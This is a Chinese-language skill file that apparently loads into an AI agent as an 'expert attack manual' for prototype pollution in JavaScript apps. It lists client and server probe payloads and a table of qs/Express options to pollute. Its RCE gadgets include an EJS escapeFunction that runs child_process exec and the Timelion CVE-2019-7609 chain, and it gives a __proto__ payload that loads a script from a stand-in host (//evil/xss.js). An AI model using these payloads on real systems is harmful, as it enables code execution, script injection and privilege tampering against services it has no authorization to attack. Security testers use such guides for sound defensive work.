---
name: prototype-pollution
description: >-
  面向 JavaScript 技术栈的原型污染测试。适用于用户输入被合并到对象中（查询参数解析器、
  JSON 请求体、深度赋值）、通过不受信任的键配置库，或在 Node 或浏览器中
  利用被污染的 Object.prototype 寻找 RCE gadget 的场景。
---

# SKILL: 原型污染 —— 专家攻击手册

> **AI LOAD INSTRUCTION**：面向客户端和服务端 JS 的专家级原型污染。涵盖 `__proto__` 与 `constructor.prototype`、merge-sink 检测、Express/qs 风格的黑盒探测，以及 gadget 链（EJS、Timelion 类模式、child_process/NODE_OPTIONS）。假定你已了解对象展开与原型继承 —— 重点在于**解析器行为**和**污染后的 sink**。

路由提示：当你看到深度合并、递归赋值、`JSON.parse` 之后接 `Object.assign`，或 URL 查询参数被转换为嵌套对象时，优先考虑 PP。

## 0. 快速开始

### 客户端首选探测

```text
#__proto__[polluted]=1
#__proto__[polluted]=polluted
#constructor[prototype][polluted]=1
```

当输入可以回显到 DOM 或框架路由中时，配合 `alert(1)` / `console` 检查来观察全局对象属性是否被污染。

```text
#__proto__[xxx]=alert(1)
```

### 服务端首选探测（JSON / form）

```json
{"__proto__":{"polluted":true}}
```

```json
{"constructor":{"prototype":{"polluted":true}}}
```

发送后，检查无关的后续响应是否出现异常的响应头/状态码/JSON 间距，或应用逻辑是否读取 `Object.prototype.polluted`（参见第 3 节检测表）。

### 快速布尔判断

如果目标代码使用了 `lodash.merge`、`deep-extend`、`hoek.applyToDefaults`，或某些 `qs`/`query-string` 配置，**提高优先级**。

---

## 1. 机制

**原型链**：访问 `obj.key` 时，如果 `obj` 没有自有属性 `key`，查找会沿着 `[[Prototype]]` 向上直到 `Object.prototype`。

**`__proto__`**：许多解析器会把字面量键 `__proto__` 当作一条魔法路径，将子属性附加到原型上。合并 `{ "__proto__": { "x": 1 } }` 在特定实现和补丁级别下可能等价于 `Object.prototype.x = 1`。

**`constructor.prototype`**：`constructor` 通常指向对象的构造函数；`constructor.prototype` 是该构造函数的原型对象。对于普通对象，它通常指向 `Object.prototype`。示例路径：

```json
{"constructor":{"prototype":{"polluted":1}}}
```

这并不总是等价于 `__proto__`（过滤逻辑、JSON 解析、Bun/Node 差异），因此**两条路径都要测试**。

**核心问题**：这不仅仅是“多了一个参数”；在未做隔离的合并逻辑中，攻击者控制的键会指向**原型对象**，从而赋予**全局**或共享模板上下文恶意属性，后续代码按正常方式读取这些属性时便会触发 gadget。

---

## 2. 客户端检测

### URL fragment

```text
https://app.example/page#__proto__[admin]=1
```

```text
https://app.example/#__proto__[xxx]=alert(1)
```

如果路由或分析代码将 fragment 解析为对象后再合并，就可能发生污染。

### `constructor.prototype` 路径

```text
#constructor[prototype][role]=admin
```

### DOM / 属性注入思路

如果框架将属性名作为对象键进行合并：

```text
__proto__[src]=//evil/xss.js
```

事件处理器风格的键（取决于具体实现）：

```text
__proto__[onerror]=alert(1)
```

**验证**：打开一个不带 fragment 的新页面，在控制台检查测试键是否仍存在于 `Object.prototype` 上；注意考虑扩展和 DevTools 的干扰。

---

## 3. 服务端检测（Express / Node，黑盒）

以下 payload 假定 body/query 会被 **qs** 或类似解析器（可能配合 `body-parser`）深度解析为对象。要观察**全局副作用**，而不仅仅是当前端点的返回值。

| Payload（JSON 示例） | 预期可观察信号 |
|----------------------|----------------|
| `{"__proto__":{"parameterLimit":1}}` | 后续请求中的多参数解析被忽略或表现异常（`qs` 风格的 `parameterLimit`） |
| `{"__proto__":{"ignoreQueryPrefix":true}}` | 类似 `??foo=bar` 的双问号前缀被接受，或行为发生显著变化 |
| `{"__proto__":{"allowDots":true}}` | 类似 `?foo.bar=baz` 的嵌套键通过点号表示法展开 |
| `{"__proto__":{"json spaces":" "}}` | JSON 序列化响应中出现额外空格（`JSON.stringify` 的间距设置被污染） |
| `{"__proto__":{"exposedHeaders":["foo"]}}` | CORS 响应包含与 `foo` 相关的响应头（如果框架从原型读取配置） |
| `{"__proto__":{"status":510}}` | 某些响应状态变为 510 或其他异常状态码（应用从对象读取 `status`） |

**操作提示**：先发送污染请求，再发送一个**干净**请求来观察持久性；连接池和 worker 生命周期会影响影响是否全局可见。

---

## 4. 利用 gadget

| 目标 / 场景 | Payload 或模式 | 备注 |
|-------------|------------|------|
| **EJS** | `{"__proto__":{"client":1,"escapeFunction":"JSON.stringify; process.mainModule.require('child_process').exec('COMMAND')"}}` | 如果 `escapeFunction` 等模板引擎选项是从被污染的原型读取的，这可能导致 RCE；强烈依赖版本/配置 |
| **Timelion 表达式链（CVE-2019-7609）** | `.es(*).props(label.__proto__.env.AAAA='require("child_process").exec("COMMAND")')` | 历史利用链：原型污染 + timeline 表达式执行；有助于理解**表达式 + PP** 的组合 |
| **Node `child_process`** | 污染 `shell`、`argv0`、`env`、`NODE_OPTIONS` 等（会被合并进 `exec`/`fork` 的选项对象） | 取决于后续代码是否调用 `spawn`/`fork` 并从原型链读取选项 |
| **通用 constructor 路径** | `{"constructor":{"prototype":{"foo":"bar"}}}` | 绕过仅过滤 `__proto__` 键的弱校验 |

**利用链思维**：污染 -> 依赖项读取 `obj.settings.xxx` 时不检查 `hasOwnProperty` -> RCE / SSRF / 路径遍历。

---

## 5. 工具

| 项目 | 用途 |
|------|------|
| **yeswehack/pp-finder** | 帮助定位易发生 PP 的合并点与模式 |
| **yuske/silent-spring** | 围绕原型污染攻击面的研究与检测 |
| **yuske/server-side-prototype-pollution** | 服务端 PP 测试套件/方法论 |
| **BlackFan/client-side-prototype-pollution** | 浏览器端 PP 案例与 payload |
| **portswigger/server-side-prototype-pollution** | Burp 生态扩展 / 配套材料 |
| **msrkp/PPScan** | 扫描/验证辅助工具 |

优先在**已授权**目标上使用；自动化工具可能对有状态应用造成副作用。

---

## 6. 决策树

```
                    Input merged into nested object?
                    (query, JSON, GraphQL vars, YAML→JSON)
                                |
               NO --------------+-------------- YES
               |                              |
        Other vuln class                Parser allows __proto__ /
                                        constructor.prototype keys?
                                                    |
                                    NO --------------+-------------- YES
                                    |                              |
                             Check unicode /                    Confirm global effect:
                             bypass of key names               clean follow-up request
                                    |                              |
                                    +--------------+----------------+
                                                   |
                                                   v
                                    Gadget present? (template, spawn, JSON.stringify opts, CORS)
                                                   |
                              NO ------------------+------------------ YES
                              |                                         |
                       Report PP as DoS /              Build minimal RCE or
                       logic impact                   high-impact PoC
                              |                                         |
                              +---------------------+-------------------+
                                                    |
                                                    v
                              Client-side: fragment / DOM / third-party script
                              Server-side: qs/body-parser/lodash/deep-merge version audit
```

---

## 相关路由

- 输入路由与多注入并行入口 -> [注入测试路由](../injection-checking/SKILL.md)。
- 模板执行链（非 PP）-> [SSTI](../ssti-server-side-template-injection/SKILL.md)。
- 不安全的反序列化（非 JS 原型）-> [反序列化](../deserialization-insecure/SKILL.md)。
